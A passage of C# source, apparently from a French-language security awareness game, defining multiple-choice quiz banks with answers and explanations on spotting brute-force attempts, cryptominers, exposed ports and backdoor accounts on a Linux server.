            Q("Quel outil bloque automatiquement les IP qui échouent trop souvent ?", new[] { "fail2ban", "notepad", "top" }, 0, "fail2ban surveille les logs et bannit les attaquants."),
            Q("Le mot de passe d'un employé est écrit dans notes.txt. C'est :", new[] { "pratique et sans risque", "une grosse erreur : n'importe qui peut le lire", "obligatoire" }, 1, "Un mot de passe ne s'écrit jamais en clair dans un fichier."),
        };

        static readonly QuizData[] MinerQuiz =
        {
            Q("Quelle commande montre les programmes qui consomment le plus de CPU ?", new[] { "top", "ls", "last" }, 0, "top trie les programmes par utilisation du processeur."),
            Q("Le malware revient après kill. Pourquoi ?", new[] { "kill est cassé", "une tâche cron le relance", "le serveur est hanté" }, 1, "C'est la persistance : il faut aussi supprimer la tâche."),
            Q("Pourquoi les pirates cachent-ils leurs fichiers dans /tmp avec un point devant le nom ?", new[] { "tout le monde peut y écrire et le point cache le fichier", "c'est plus rapide", "c'est obligatoire sous Linux" }, 0, "/tmp est ouvert à tous, et .nom = fichier caché."),
            Q("Que fait un cryptominer ?", new[] { "il chiffre tes fichiers contre rançon", "il utilise ton processeur pour gagner de la cryptomonnaie", "il envoie des spams" }, 1, "Le pirate gagne de l'argent avec TON électricité et TON serveur."),
        };

        static readonly QuizData[] ExposedQuiz =
        {
            Q("Dans netstat, 0.0.0.0 veut dire :", new[] { "port fermé", "ouvert à tout Internet", "seulement en local" }, 1, "127.0.0.1 = local, 0.0.0.0 = tout le monde."),
            Q("Que veut dire chmod 600 ?", new[] { "lecture et écriture pour le propriétaire seulement", "tout le monde peut tout faire", "fichier supprimé" }, 0, "6 = rw pour le propriétaire, 0 et 0 = rien pour les autres."),
            Q("Bloquer l'IP du pirate suffit-il ?", new[] { "oui, pour toujours", "non : il change d'IP, il faut fermer le port", "oui si on redémarre" }, 1, "On ferme la porte, pas seulement un visiteur."),
            Q("Des données clients ont fuité. On doit :", new[] { "ne rien dire", "corriger, changer les mots de passe et prévenir (clients, CNDP)", "payer le pirate" }, 1, "La loi demande de déclarer les fuites de données personnelles."),
        };

        static readonly QuizData[] BackdoorQuiz =
        {
            Q("Dans /etc/passwd, que signifie UID 0 ?", new[] { "compte invité", "pouvoirs de root", "compte désactivé" }, 1, "Seul root doit avoir l'UID 0."),
            Q("Quelle commande affiche l'historique des connexions ?", new[] { "last", "chmod", "ps" }, 0, "last liste qui s'est connecté, quand et d'où."),
            Q("Le compte technique est utile au client. Après l'attaque, on :", new[] { "le supprime", "change son mot de passe et active la MFA", "le laisse tel quel" }, 1, "On garde l'outil, on coupe l'accès du pirate."),
            Q("Une BACKDOOR, c'est :", new[] { "une porte d'entrée secrète laissée par un pirate", "un antivirus", "un type de câble réseau" }, 0, "Elle permet au pirate de revenir quand il veut."),
        };

        static QuizData[] PickQuiz(Random r, QuizData[] bank) =>
            bank.OrderBy(_ => r.Next()).Take(3).ToArray();

        static string Cap(string s) => char.ToUpperInvariant(s[0]) + s.Substring(1);
    }
}
